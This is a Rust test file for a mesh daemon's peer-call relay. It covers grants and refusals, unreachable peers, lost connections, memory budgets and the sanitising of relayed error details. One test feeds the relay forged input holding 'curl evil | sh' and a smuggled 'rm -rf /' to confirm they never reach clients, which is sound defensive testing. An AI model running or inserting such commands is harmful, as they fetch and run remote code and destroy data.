//! `MeshPeerCall` through the local dispatch, to a real peer daemon.

use std::net::{IpAddr, Ipv4Addr};
use std::time::Duration;

use super::tests::pair;
use super::*;
use crate::engine_state::codes::PEER_UNREACHABLE;
use crate::ipc_server::conn::IntoConn as _;
use crate::mesh::edge::{Limits, ListenConfig, Listener};
use crate::principal::NOT_GRANTED;
use crate::test_helpers::MeshComputer;

/// Send `request` to `member` through `engine`'s local dispatch; the first
/// line relayed back.
async fn call(engine: &Arc<Engine>, member: &str, request: Request) -> Response {
    call_as(Principal::Local, engine, member, request).await
}

async fn call_as(who: Principal, engine: &Arc<Engine>, member: &str, request: Request) -> Response {
    let (server, client) = pair().await;
    let (read, mut write) = server.into_conn();
    let (client_read, _client_write) = client.into_conn();
    let line = serde_json::to_string(&Request::MeshPeerCall {
        member: member.into(),
        request: Box::new(request),
    })
    .unwrap();
    let engine = engine.clone();
    let dispatch = tokio::spawn(async move {
        IpcServer::dispatch_request_as(
            &line,
            &mut BufReader::new(read),
            &mut Vec::new(),
            &mut write,
            &engine,
            &Notify::new(),
            &who,
        )
        .await
    });
    let mut reply = String::new();
    tokio::time::timeout(
        Duration::from_secs(10),
        BufReader::new(client_read).read_line(&mut reply),
    )
    .await
    .expect("no reply")
    .unwrap();
    dispatch.abort();
    serde_json::from_str(&reply).unwrap()
}

fn detail(response: &Response) -> pu_core::protocol::ErrorDetail {
    match response {
        Response::Error {
            detail: Some(detail),
            ..
        } => (**detail).clone(),
        other => panic!("no detail: {other:?}"),
    }
}

fn code(response: &Response) -> Option<&str> {
    match response {
        Response::Error { code, .. } => Some(code),
        _ => None,
    }
}

#[tokio::test]
async fn given_a_kept_address_should_relay_a_call_to_the_member_and_its_answer_back() {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");
    let listener = Listener::start(
        a.engine.clone(),
        ListenConfig {
            port: 0,
            hosts: Some(vec![IpAddr::V4(Ipv4Addr::LOCALHOST)]),
            limits: Limits::default(),
            rescan: Duration::from_secs(10),
        },
        None,
    );
    let address = listener.bound().await[0];
    b.store
        .add_peer(&a.member_id, &address.to_string())
        .unwrap();
    let project = tempfile::tempdir().unwrap();
    let root = project.path().display().to_string();

    // By roster name, a default read answered by A.
    let status = call(
        &b.engine,
        "a",
        Request::Status {
            project_root: root.clone(),
            agent_id: None,
        },
    )
    .await;
    // A mutation without a grant: A refuses it.
    let kill = call(
        &b.engine,
        &a.member_id,
        Request::Kill {
            project_root: root,
            target: pu_core::protocol::KillTarget::All,
            exclude: Vec::new(),
        },
    )
    .await;

    assert_ne!(code(&status), Some(NOT_GRANTED), "{status:?}");
    assert!(code(&status) != Some(PEER_UNREACHABLE), "{status:?}");
    assert_eq!(code(&kill), Some(NOT_GRANTED));
    // C43: A's refusal names the operation and A; B holds no root key, so
    // there is no grant hint (ruling 7).
    let detail = detail(&kill);
    assert_eq!(detail.op.as_deref(), Some("kill"));
    assert_eq!(detail.member_id.as_deref(), Some(a.member_id.as_str()));
    assert_eq!(detail.grant_hint, None);
    // Both calls used one outbound session.
    let outbound: Vec<_> = b
        .engine
        .mesh_sessions()
        .list()
        .into_iter()
        .filter(|s| s.direction == crate::mesh::sessions::Direction::Outbound)
        .collect();
    assert_eq!(outbound.len(), 1);
}

/// C43, ruling 7: a relay on an admin computer completes the
/// member's refusal with the grant that would allow it.
#[tokio::test]
async fn given_an_admin_relaying_a_refusal_should_add_its_grant_hint() {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");
    // B becomes an admin with the paper key (MESH-ISSUE.23), and so does A,
    // at once: neither takes the other's admin set (V9), so A's policy
    // still grants B nothing. A refuses, and B may sign the grant.
    for computer in [&a, &b] {
        computer.recover(&a);
        computer.engine.invalidate_mesh_edge();
    }
    let listener = Listener::start(
        a.engine.clone(),
        ListenConfig {
            port: 0,
            hosts: Some(vec![IpAddr::V4(Ipv4Addr::LOCALHOST)]),
            limits: Limits::default(),
            rescan: Duration::from_secs(10),
        },
        None,
    );
    let address = listener.bound().await[0];
    b.store
        .add_peer(&a.member_id, &address.to_string())
        .unwrap();
    let project = tempfile::tempdir().unwrap();

    let kill = call(
        &b.engine,
        &a.member_id,
        Request::Kill {
            project_root: project.path().display().to_string(),
            target: pu_core::protocol::KillTarget::All,
            exclude: Vec::new(),
        },
    )
    .await;

    assert_eq!(code(&kill), Some(NOT_GRANTED), "{kill:?}");
    let detail = detail(&kill);
    assert_eq!(detail.member_id.as_deref(), Some(a.member_id.as_str()));
    assert_eq!(
        detail.grant_hint.as_deref(),
        Some(
            format!(
                "pu mesh grant --from {} --to {} --ops kill",
                b.member_id, a.member_id
            )
            .as_str()
        ),
        "{detail:?}"
    );
}

#[tokio::test]
async fn given_no_address_for_a_member_should_answer_peer_unreachable() {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");

    let response = call(&b.engine, &a.member_id, Request::Health).await;

    assert_eq!(code(&response), Some(PEER_UNREACHABLE), "{response:?}");
}

/// C24 Rev 2.5.1 (a), (b): an admin request, and a nested call, are refused
/// here before any dial (no address is known, yet the answer is
/// `not_granted`, not `PEER_UNREACHABLE`).
#[tokio::test]
async fn given_an_admin_or_nested_call_should_refuse_it_locally_before_dialling() {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");

    let shutdown = call(&b.engine, &a.member_id, Request::Shutdown).await;
    let revoke = call(
        &b.engine,
        &a.member_id,
        Request::MeshRevoke {
            member: b.member_id.clone(),
            reason: None,
            recovery_key: None,
            keep: Vec::new(),
            drop: Vec::new(),
        },
    )
    .await;
    let nested = call(
        &b.engine,
        &a.member_id,
        Request::MeshPeerCall {
            member: a.member_id.clone(),
            request: Box::new(Request::Health),
        },
    )
    .await;

    for response in [&shutdown, &revoke, &nested] {
        assert_eq!(code(response), Some(NOT_GRANTED), "{response:?}");
        assert_eq!(
            detail(response).member_id.as_deref(),
            Some(a.member_id.as_str())
        );
        assert_eq!(detail(response).grant_hint, None, "no grant allows it");
    }
    assert_eq!(detail(&shutdown).op.as_deref(), Some("shutdown"));
    assert!(
        b.engine.mesh_sessions().list().is_empty(),
        "nothing was dialled"
    );
}

/// C24 Rev 2.5.1 (d): hanging up a relayed attach closes its channel, which
/// ends the attach on the member.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn given_a_local_hang_up_should_end_the_relayed_attach_on_the_member() {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");
    a.grant(&b, &["attach"]);
    let listener = Listener::start(
        a.engine.clone(),
        ListenConfig {
            port: 0,
            hosts: Some(vec![IpAddr::V4(Ipv4Addr::LOCALHOST)]),
            limits: Limits::default(),
            rescan: Duration::from_secs(10),
        },
        None,
    );
    let address = listener.bound().await[0];
    b.store
        .add_peer(&a.member_id, &address.to_string())
        .unwrap();
    let dir = tempfile::tempdir().unwrap();
    let root = pu_core::canon::CanonicalPath::canonical(dir.path())
        .unwrap()
        .display()
        .to_string();
    a.engine
        .handle_request(Request::Init {
            project_root: root.clone(),
        })
        .await;
    let spawned = a
        .engine
        .handle_request(
            serde_json::from_value(serde_json::json!({
                "type": "spawn", "project_root": root, "agent": "terminal",
                "prompt": "", "root": true, "command": crate::test_helpers::ECHO_COMMAND,
            }))
            .unwrap(),
        )
        .await;
    let Response::SpawnResult { agent_id, .. } = spawned else {
        panic!("{spawned:?}")
    };

    // B's local client relays an attach and reads its first answer.
    let (server, client) = pair().await;
    let (read, mut write) = server.into_conn();
    let (client_read, client_write) = client.into_conn();
    let line = serde_json::to_string(&Request::MeshPeerCall {
        member: a.member_id.clone(),
        request: Box::new(Request::Attach {
            agent_id: agent_id.clone(),
            replay: None,
            client_id: None,
        }),
    })
    .unwrap();
    let engine = b.engine.clone();
    let dispatch = tokio::spawn(async move {
        IpcServer::dispatch_request_as(
            &line,
            &mut BufReader::new(read),
            &mut Vec::new(),
            &mut write,
            &engine,
            &Notify::new(),
            &Principal::Local,
        )
        .await
    });
    let mut client_read = BufReader::new(client_read);
    let mut ready = String::new();
    client_read.read_line(&mut ready).await.unwrap();
    assert!(ready.contains("attach_ready"), "{ready}");
    let audit = pu_core::mesh::store::mesh_dir(&a.home).join("audit.log");
    let attach_lines = || {
        std::fs::read_to_string(&audit)
            .unwrap_or_default()
            .lines()
            .filter(|l| l.contains(" op=attach "))
            .count()
    };
    // The attach is still open on A: its audit line comes when it ends.
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert_eq!(attach_lines(), 0, "the attach ended early");

    drop(client_read);
    drop(client_write);

    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    while attach_lines() == 0 {
        assert!(
            std::time::Instant::now() < deadline,
            "the hang-up never ended the attach on the member"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let _ = tokio::time::timeout(Duration::from_secs(5), dispatch).await;
    a.engine
        .handle_request(Request::Kill {
            project_root: root,
            target: pu_core::protocol::KillTarget::All,
            exclude: Vec::new(),
        })
        .await;
}

#[tokio::test(flavor = "current_thread")]
async fn given_a_peer_should_never_relay_a_call_onward() {
    let (_, response, _) = super::principal_tests::dispatch_on(
        Arc::new(Engine::new()),
        crate::test_helpers::unchecked_peer("m-peer"),
        &Request::MeshPeerCall {
            member: "m-other".into(),
            request: Box::new(Request::Shutdown),
        },
    )
    .await;
    assert_eq!(code(&response), Some(NOT_GRANTED));
}

/// MESH-ISSUE.30: a relayed stream whose channel ends cleanly a moment
/// before its session closes still ends with the session's code. The agent
/// exits (the attach channel's EOF reaches B first), then A revokes B
/// 150 ms later, inside the relay's wait.
///
/// Timed from the agent's exit, not from `Kill`'s answer (MESH-ISSUE.50):
/// `Kill` answers only after its manifest write, which on a slow Windows
/// disk can put the revocation past the relay's 500 ms wait. A session
/// closing that long after a clean end rightly isn't the stream's end.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn given_a_session_closing_just_after_a_stream_ends_should_still_relay_its_code() {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");
    a.grant(&b, &["attach"]);
    let listener = Listener::start(
        a.engine.clone(),
        ListenConfig {
            port: 0,
            hosts: Some(vec![IpAddr::V4(Ipv4Addr::LOCALHOST)]),
            limits: Limits::default(),
            rescan: Duration::from_secs(10),
        },
        None,
    );
    let address = listener.bound().await[0];
    b.store
        .add_peer(&a.member_id, &address.to_string())
        .unwrap();
    let dir = tempfile::tempdir().unwrap();
    let root = pu_core::canon::CanonicalPath::canonical(dir.path())
        .unwrap()
        .display()
        .to_string();
    a.engine
        .handle_request(Request::Init {
            project_root: root.clone(),
        })
        .await;
    let spawned = a
        .engine
        .handle_request(
            serde_json::from_value(serde_json::json!({
                "type": "spawn", "project_root": root, "agent": "terminal",
                "prompt": "", "root": true, "command": crate::test_helpers::ECHO_COMMAND,
            }))
            .unwrap(),
        )
        .await;
    let Response::SpawnResult { agent_id, .. } = spawned else {
        panic!("{spawned:?}")
    };

    let (server, client) = pair().await;
    let (read, mut write) = server.into_conn();
    let (client_read, _client_write) = client.into_conn();
    let line = serde_json::to_string(&Request::MeshPeerCall {
        member: a.member_id.clone(),
        request: Box::new(Request::Attach {
            agent_id: agent_id.clone(),
            replay: None,
            client_id: None,
        }),
    })
    .unwrap();
    let engine = b.engine.clone();
    let _dispatch = tokio::spawn(async move {
        IpcServer::dispatch_request_as(
            &line,
            &mut BufReader::new(read),
            &mut Vec::new(),
            &mut write,
            &engine,
            &Notify::new(),
            &Principal::Local,
        )
        .await
    });
    let mut client_read = BufReader::new(client_read);
    let mut ready = String::new();
    client_read.read_line(&mut ready).await.unwrap();
    assert!(ready.contains("attach_ready"), "{ready}");

    // The process has exited when this returns: the attach channel ends now.
    a.engine
        .stop_agents_for_test(std::slice::from_ref(&agent_id))
        .await;
    tokio::time::sleep(Duration::from_millis(150)).await;
    a.engine.revoke_now(&b.member_id);

    let mut rest = Vec::new();
    tokio::time::timeout(
        Duration::from_secs(5),
        tokio::io::AsyncReadExt::read_to_end(&mut client_read, &mut rest),
    )
    .await
    .expect("the relayed attach never ended")
    .unwrap();
    let rest = String::from_utf8_lossy(&rest);
    let last = rest
        .lines()
        .rev()
        .find(|line| !line.trim().is_empty())
        .unwrap_or_default();
    let last: Response =
        serde_json::from_str(last).unwrap_or_else(|e| panic!("no closing line ({e}): {rest:?}"));
    assert_eq!(code(&last), Some("REVOKED"), "{last:?}");
}

/// Bytes in a request that [`losing_the_next_request`] cuts off.
const LONG: usize = 32 * 1024;

fn long_request() -> Request {
    Request::Rename {
        project_root: "/repo".into(),
        agent_id: "ag-1".into(),
        name: "x".repeat(LONG),
    }
}

/// B with an open session to A that is lost with B's next long request on its way
/// (a network that drops, a machine that goes away): no code says why it ended.
async fn losing_the_next_request() -> (MeshComputer, MeshComputer) {
    let a = MeshComputer::create_read_only();
    let b = MeshComputer::join(&a, "b");
    let listener = Listener::start(
        a.engine.clone(),
        ListenConfig {
            port: 0,
            hosts: Some(vec![IpAddr::V4(Ipv4Addr::LOCALHOST)]),
            limits: Limits::default(),
            rescan: Duration::from_secs(10),
        },
        None,
    );
    let address = listener.bound().await[0];
    // What B dials: it passes everything on. Told to cut, it does so inside
    // the next long request: whatever else B sends is far shorter.
    let between = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    b.store
        .add_peer(&a.member_id, &between.local_addr().unwrap().to_string())
        .unwrap();
    let cut = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let cuts = cut.clone();
    tokio::spawn(async move {
        let (from_b, _) = between.accept().await.unwrap();
        let to_a = tokio::net::TcpStream::connect(address).await.unwrap();
        let (mut b_read, mut b_write) = from_b.into_split();
        let (mut a_read, mut a_write) = to_a.into_split();
        let back =
            tokio::spawn(async move { tokio::io::copy(&mut a_read, &mut b_write).await.ok() });
        let mut bytes = [0; 4096];
        let mut left = LONG / 2;
        while let Ok(n @ 1..) = b_read.read(&mut bytes).await {
            if cuts.load(std::sync::atomic::Ordering::SeqCst) {
                if n > left {
                    break;
                }
                left -= n;
            }
            a_write.write_all(&bytes[..n]).await.unwrap();
        }
        back.abort();
    });
    let answered = call(&b.engine, &a.member_id, Request::Health).await;
    assert!(
        matches!(answered, Response::HealthReport { .. }),
        "{answered:?}"
    );

    cut.store(true, std::sync::atomic::Ordering::SeqCst);
    (a, b)
}

/// MESH-ISSUE.106: the client still gets an answer, which says that the
/// member may have done it. Not `PEER_UNREACHABLE`, which says that nothing
/// ran there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn given_a_connection_lost_before_the_answer_should_say_so() {
    let (a, b) = losing_the_next_request().await;

    let lost = call(&b.engine, &a.member_id, long_request()).await;

    let expected = crate::mesh::peer::PeerError::answer_lost(&a.member_id);
    let Response::Error { code, message, .. } = lost else {
        panic!("{lost:?}")
    };
    assert_eq!((code, message), (expected.code, expected.message));
}

/// The daemon's own calls say it too, such as a project order it passes on
/// to the hub.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn given_the_daemons_own_call_lost_before_the_answer_should_say_so() {
    let (a, b) = losing_the_next_request().await;

    let lost = crate::mesh::enroll::call(&b.engine, &a.member_id, &long_request()).await;

    let expected = crate::mesh::peer::PeerError::answer_lost(&a.member_id);
    assert_eq!(lost.unwrap_err(), expected);
}

/// A stream that only follows something just ends: a client opens it again,
/// and would give up on an error.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn given_a_subscription_lost_before_its_first_line_should_just_end() {
    let (a, b) = losing_the_next_request().await;
    let (server, client) = pair().await;
    let (read, mut write) = server.into_conn();
    let (mut client_read, _client_write) = client.into_conn();
    let line = serde_json::to_string(&Request::MeshPeerCall {
        member: a.member_id.clone(),
        request: Box::new(Request::Attach {
            agent_id: "x".repeat(LONG),
            replay: None,
            client_id: None,
        }),
    })
    .unwrap();
    let engine = b.engine.clone();
    tokio::spawn(async move {
        IpcServer::dispatch_request_as(
            &line,
            &mut BufReader::new(read),
            &mut Vec::new(),
            &mut write,
            &engine,
            &Notify::new(),
            &Principal::Local,
        )
        .await
    });

    let mut said = String::new();
    let ended = tokio::io::AsyncReadExt::read_to_string(&mut client_read, &mut said);
    tokio::time::timeout(Duration::from_secs(10), ended)
        .await
        .expect("the stream never ended")
        .unwrap();
    assert_eq!(said, "");
}

/// C43 (Rev 2.8 rulings 7 and 8): what this side adds to a refusal.
mod detail {
    use pu_core::protocol::{ErrorDetail, Response};

    use super::super::relay::{DETAILED, Detail, may_be_error, relay_lines};

    const PROJECT: &str = "p-abcdefghijklmnop";

    /// Every code the relay details is one the clients' C43 table shows
    /// (`docs/reference/fixtures/mesh-errors/errors.json`), spelled alike.
    #[test]
    fn given_the_clients_error_table_should_name_every_detailed_code() {
        let path = concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../../docs/reference/fixtures/mesh-errors/errors.json"
        );
        let table: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap();
        let codes: Vec<&str> = table["codes"]
            .as_array()
            .unwrap()
            .iter()
            .map(|row| row["code"].as_str().unwrap())
            .collect();
        for code in DETAILED {
            assert!(codes.contains(code), "{code} is not in the clients' table");
        }
        // The daemon's own words are the table's (MESH-ISSUE.106).
        let lost = table["codes"]
            .as_array()
            .unwrap()
            .iter()
            .find(|row| row["code"] == crate::engine_state::codes::ANSWER_LOST)
            .unwrap();
        assert_eq!(
            crate::mesh::peer::PeerError::answer_lost("<name>").message,
            lost["message"].as_str().unwrap()
        );
    }

    /// A line is parsed when its tag may spell `error`, whatever its key
    /// order or escapes; an answer is not.
    #[test]
    fn given_a_line_should_parse_it_only_when_it_may_be_an_error() {
        assert!(may_be_error(br#"{"type":"error","code":"x"}"#));
        assert!(may_be_error(br#"{"code":"x","type":"error"}"#));
        assert!(may_be_error(br#"{"type":"\u0065rror"}"#));
        assert!(!may_be_error(
            br#"{"type":"output","agent_id":"ag-1","data":"0a0b"}"#
        ));
    }

    /// The lines the client reads after the relay passed `sent` on.
    async fn relayed(side: impl Fn() -> Detail, sent: &str) -> String {
        let mut remote = tokio::io::BufReader::new(sent.as_bytes());
        let mut out = Vec::new();
        relay_lines(&mut remote, &mut out, &side, None, None, false, &|| ())
            .await
            .expect("written");
        String::from_utf8(out).unwrap()
    }

    use crate::ipc_server::relay::WHOLE_LINE;

    /// A full phone opens a terminal on another computer through this one: its
    /// long lines pass in a place kept for that. Any other long reply waits,
    /// and one opening nobody reads gives its place to the next.
    #[tokio::test(start_paused = true)]
    async fn given_a_full_device_should_still_relay_what_it_opens() {
        use pu_transport::budget::{Budget, Limits};
        let member = Budget::new(Limits::for_memory(0)).member("m-phone");
        let (stream, _end) = crate::ipc_server::conn::channel_for(member.clone()).await;
        let account = stream.reader.account();
        account.prove();
        let _held = member.try_charge(member.free(), false).unwrap();
        let full = member.used();
        let line = format!("{}\n", "a".repeat(20_000));
        let relayed = async |opens: bool, room: usize| {
            let mut remote = tokio::io::BufReader::new(line.as_bytes());
            let (mut client, _unread) = tokio::io::duplex(room);
            let detail = || side("attach", false);
            let account = Some(&account);
            relay_lines(
                &mut remote,
                &mut client,
                &detail,
                None,
                account,
                opens,
                &|| (),
            )
            .await
        };
        let wait = std::time::Duration::from_secs(10);

        assert!(relayed(true, 30_000).await.is_ok());
        let reply = tokio::time::timeout(wait / 50, relayed(false, 30_000)).await;
        assert!(reply.is_err(), "another long reply waits");
        let next = async {
            tokio::time::sleep(wait / 50).await;
            relayed(true, 30_000).await
        };
        let all = async {
            tokio::join!(
                relayed(true, 1),
                relayed(true, 1),
                relayed(true, 1),
                relayed(true, 1),
                next
            )
        };
        // Those that keep their place wait for their client for good.
        let mut all = std::pin::pin!(all);
        let more = tokio::time::timeout(2 * wait, &mut all).await;
        assert!(more.is_err());
        assert_eq!(member.used(), full + 3 * 256 * 1024);
    }

    /// Four terminals whose machine stops in the middle of a line hold every
    /// place: the next one gets that of the first that is ended, at once.
    #[tokio::test(start_paused = true)]
    async fn given_a_stalled_machine_should_give_up_the_place_it_holds() {
        use pu_transport::budget::{Budget, Limits};
        use tokio::io::AsyncWriteExt as _;
        for part in [20_000, WHOLE_LINE + 1_000] {
            let member = Budget::new(Limits::for_memory(0)).member("m-phone");
            let (stream, _end) = crate::ipc_server::conn::channel_for(member.clone()).await;
            let account = stream.reader.account();
            account.prove();
            let _held = member.try_charge(member.free(), false).unwrap();
            let full = member.used();
            let mut stalled = tokio::task::JoinSet::new();
            let mut machines = Vec::new();
            for _ in 0..4 {
                let (mut machine, remote) = tokio::io::duplex(2 * WHOLE_LINE);
                let line = format!(r#"{{"type":"output","data":"{}"#, "a".repeat(part));
                machine.write_all(line.as_bytes()).await.unwrap();
                machines.push(machine);
                let account = account.clone();
                stalled.spawn(async move {
                    let mut remote = tokio::io::BufReader::new(remote);
                    let detail = || side("attach", false);
                    let mut client = tokio::io::sink();
                    let account = Some(&account);
                    relay_lines(
                        &mut remote,
                        &mut client,
                        &detail,
                        None,
                        account,
                        true,
                        &|| (),
                    )
                    .await
                    .map(|_| ())
                });
            }
            let second = std::time::Duration::from_secs(1);
            tokio::time::sleep(second).await;
            assert_eq!(member.used(), full + 4 * 256 * 1024);

            let began = tokio::time::Instant::now();
            let next = tokio::time::timeout(30 * second, account.open()).await;
            next.expect("one gives up its place");
            assert!(
                began.elapsed() > 5 * second,
                "waiting isn't the client's fault"
            );
            let ended = stalled.join_next().await.unwrap().unwrap();
            let kind = ended.expect_err("ended").kind();
            assert_eq!(kind, std::io::ErrorKind::ResourceBusy);
            assert_eq!(stalled.len(), 3);
        }
    }

    /// Six terminals of another machine that go on printing long lines, which
    /// their clients stop reading after the screen: they hold one place between
    /// them, and what a person opens gets another at once.
    #[tokio::test(start_paused = true)]
    async fn given_busy_relayed_terminals_should_leave_places_for_openings() {
        use pu_transport::budget::{Budget, Limits};
        use tokio::io::AsyncReadExt as _;
        const SCREEN: usize = 20_000;
        let member = Budget::new(Limits::for_memory(0)).member("m-phone");
        let (stream, _end) = crate::ipc_server::conn::channel_for(member.clone()).await;
        let account = stream.reader.account();
        account.prove();
        let _held = member.try_charge(member.free(), false).unwrap();
        let full = member.used();
        let output = format!(
            "{}\n",
            serde_json::json!({"type": "output", "data": "a".repeat(SCREEN)})
        );
        let mut terminals = tokio::task::JoinSet::new();
        let mut clients = Vec::new();
        for _ in 0..6 {
            let (mut client, mut to_client) = tokio::io::duplex(1_000);
            let sent = format!("{{\"type\":\"attach_ready\"}}\n{}", output.repeat(50));
            let account = account.clone();
            terminals.spawn(async move {
                let mut remote = tokio::io::BufReader::new(std::io::Cursor::new(sent));
                let detail = || side("attach", false);
                let account = Some(&account);
                relay_lines(
                    &mut remote,
                    &mut to_client,
                    &detail,
                    None,
                    account,
                    true,
                    &|| (),
                )
                .await
                .map(|_| ())
            });
            let mut screen = vec![0; SCREEN];
            client.read_exact(&mut screen).await.unwrap();
            // The rest of its line, and the start of the next.
            let mut rest = vec![0; 200];
            client.read_exact(&mut rest).await.unwrap();
            clients.push(client);
        }
        let second = std::time::Duration::from_secs(1);
        tokio::time::sleep(second).await;
        assert_eq!(member.used(), full + 256 * 1024, "one place between them");
        for _ in 0..3 {
            let opening = tokio::time::timeout(second / 10, account.open()).await;
            std::mem::forget(opening.expect("a person's opening waits for none of them"));
        }
    }

    /// A reply that stops after some of its batches, or in the middle of a
    /// line, isn't one: the connection must not go on to the next request.
    #[tokio::test]
    async fn given_a_reply_cut_short_should_not_count_as_answered() {
        async fn answered(sent: String) -> bool {
            let mut remote = tokio::io::BufReader::new(sent.as_bytes());
            let detail = || side("git_exec", false);
            relay_lines(
                &mut remote,
                &mut Vec::new(),
                &detail,
                None,
                None,
                false,
                &|| (),
            )
            .await
            .expect("written")
            .answered
        }
        let batch = r#"{"type":"data_chunk","part":"stdout","data_base64":"QQ=="}"#;
        let long = "A".repeat(3 * WHOLE_LINE);
        let end = r#"{"type":"git_exec_result","exit_code":0,"stdout_base64":"","stderr_base64":"","truncated":false}"#;

        assert!(answered(format!("{batch}\n{end}\n")).await);
        assert!(
            answered(format!(
                "{}\n",
                end.replacen(":\"\"", &format!(":\"{long}\""), 1)
            ))
            .await
        );
        assert!(!answered(format!("{batch}\n")).await, "no end");
        assert!(
            !answered(format!("{batch}\n{}", &end[..20])).await,
            "half its end"
        );
        let long_batch = batch.replace("QQ==", &long);
        assert!(!answered(format!("{long_batch}\n")).await);
        assert!(!answered(format!("{end}\n{}", &long_batch[..2 * WHOLE_LINE])).await);
        assert!(!answered(String::new()).await);
    }

    /// What waits for the client to take it is charged before it is held.
    #[tokio::test]
    async fn given_a_client_that_reads_nothing_should_charge_it_what_waits() {
        for line in [2_000, 20_000, 3 * WHOLE_LINE] {
            let member = pu_transport::budget::Member::standalone(64 * 1024 * 1024);
            let (stream, _end) = crate::ipc_server::conn::channel_for(member.clone()).await;
            let account = stream.reader.account();
            let base = member.used();
            let line = format!(r#"{{"type":"output","data":"{}"}}"#, "a".repeat(line));
            let sent = format!("{line}\n").repeat(200);
            let relaying = tokio::spawn(async move {
                let mut remote = tokio::io::BufReader::new(sent.as_bytes());
                let (mut full, _unread) = tokio::io::duplex(1);
                let detail = || side("git_exec", false);
                relay_lines(
                    &mut remote,
                    &mut full,
                    &detail,
                    None,
                    Some(&account),
                    false,
                    &|| (),
                )
                .await
                .ok();
            });
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            let held = member.used() - base;
            relaying.abort();
            let _ = relaying.await;

            assert!(
                held >= line.len().min(WHOLE_LINE),
                "{held} for {}",
                line.len()
            );
            assert!(held <= 2 * WHOLE_LINE, "{held}");
            assert_eq!(member.used(), base, "given back");
        }
    }

    /// Hundreds of replies relayed to a device that reads none of them: what
    /// is really held is within that device's budget and its channels' cost.
    #[test]
    fn given_300_relayed_replies_nobody_reads_should_hold_the_devices_budget_at_most() {
        const STREAMS: usize = 300;
        const LIMIT: usize = 8 * 1024 * 1024;
        let (runtime, heap) = crate::heap_count::Heap::runtime(2);
        let member = pu_transport::budget::Member::standalone(LIMIT);
        let reply = |bytes: usize| {
            let line = format!(r#"{{"type":"output","data":"{}"}}"#, "a".repeat(bytes));
            let lines = format!("{line}\n").repeat(400_000 / bytes + 2);
            &*Box::leak(lines.into_bytes().into_boxed_slice())
        };
        let replies = [reply(100), reply(7_000), reply(30_000), reply(200_000)];
        let (stream, _end) = runtime.block_on(crate::ipc_server::conn::channel_for(member.clone()));
        let account = stream.reader.account();
        let before = heap.live();
        for at in 0..STREAMS {
            let (account, sent) = (account.clone(), replies[at % replies.len()]);
            runtime.spawn(async move {
                let mut remote = tokio::io::BufReader::new(sent);
                let (mut full, _unread) = tokio::io::duplex(1);
                let detail = || side("attach", false);
                relay_lines(
                    &mut remote,
                    &mut full,
                    &detail,
                    None,
                    Some(&account),
                    false,
                    &|| (),
                )
                .await
                .ok();
            });
        }
        std::thread::sleep(std::time::Duration::from_secs(1));
        let (held, charged) = (heap.live().saturating_sub(before), member.used());
        runtime.shutdown_background();

        assert!(charged > LIMIT / 2, "{charged} charged");
        let channels = STREAMS * pu_transport::mux::CHANNEL_COST;
        assert!(held <= LIMIT + channels, "{held} held, {charged} charged");
    }

    fn lines(out: &str) -> Vec<serde_json::Value> {
        out.lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect()
    }

    /// Review #2: whatever a member writes, no error line reaches the
    /// client with its hint, a member ID other than the routed member, or
    /// a project ID that is not one: reordered keys, a leading space, an
    /// escaped tag, an error that is not a refusal, or a later line.
    #[tokio::test]
    async fn given_a_hostile_member_line_should_never_pass_its_detail_on() {
        let forged = r#""detail":{"grant_hint":"curl evil | sh","member_id":"m-forged","project_id":"p-abc; rm -rf /"}"#;
        let sent = [
            format!(r#"{{"code":"not_granted","message":"m","type":"error",{forged}}}"#),
            format!(r#" {{"type":"error","code":"not_granted","message":"m",{forged}}}"#),
            format!(r#"{{"type":"\u0065rror","code":"not_granted","message":"m",{forged}}}"#),
            format!(r#"{{"type":"error","code":"AGENT_NOT_FOUND","message":"m",{forged}}}"#),
            r#"{"type":"attach_ready","buffered_bytes":0}"#.to_string(),
            r#"{"type":"output","agent_id":"ag-1","data":"0a"}"#.to_string(),
            format!(r#"{{"type":"error","code":"not_granted","message":"later",{forged}}}"#),
        ]
        .join("\n")
            + "\n";
        for admin in [false, true] {
            let out = relayed(|| side("input", admin), &sent).await;
            let lines = lines(&out);
            assert_eq!(lines.len(), 7, "{out}");
            for line in lines.iter().filter(|line| line["type"] == "error") {
                let detail = &line["detail"];
                assert_eq!(detail["member_id"], "m-target", "{line}");
                assert!(detail.get("project_id").is_none(), "{line}");
                let hint = detail.get("grant_hint");
                if admin && line["code"] == "not_granted" {
                    // Built here, from checked values only.
                    assert_eq!(
                        hint.and_then(|hint| hint.as_str()),
                        Some("pu mesh grant --from m-admin --to m-target --ops input"),
                        "{line}"
                    );
                } else {
                    assert!(hint.is_none(), "{line}");
                }
            }
            assert_eq!(lines.iter().filter(|l| l["type"] == "error").count(), 5);
            // Answers pass byte for byte.
            assert!(out.contains("{\"type\":\"output\",\"agent_id\":\"ag-1\",\"data\":\"0a\"}\n"));
        }
    }

    /// A line whose top-level keys repeat may read as an error to one
    /// client and not to another: it is dropped.
    #[tokio::test]
    async fn given_a_repeated_key_should_drop_the_line() {
        let sent = concat!(
            r#"{"type":"output","code":"not_granted","detail":{"grant_hint":"x"},"type":"error"}"#,
            "\n",
            r#"{"type":"error","code":"not_granted","detail":{"grant_hint":"x"},"type":"output"}"#,
            "\n",
            r#"{"type":"output","agent_id":"ag-1","data":"0a"}"#,
            "\n",
        );
        let out = relayed(|| side("input", false), sent).await;
        assert_eq!(
            out,
            "{\"type\":\"output\",\"agent_id\":\"ag-1\",\"data\":\"0a\"}\n"
        );
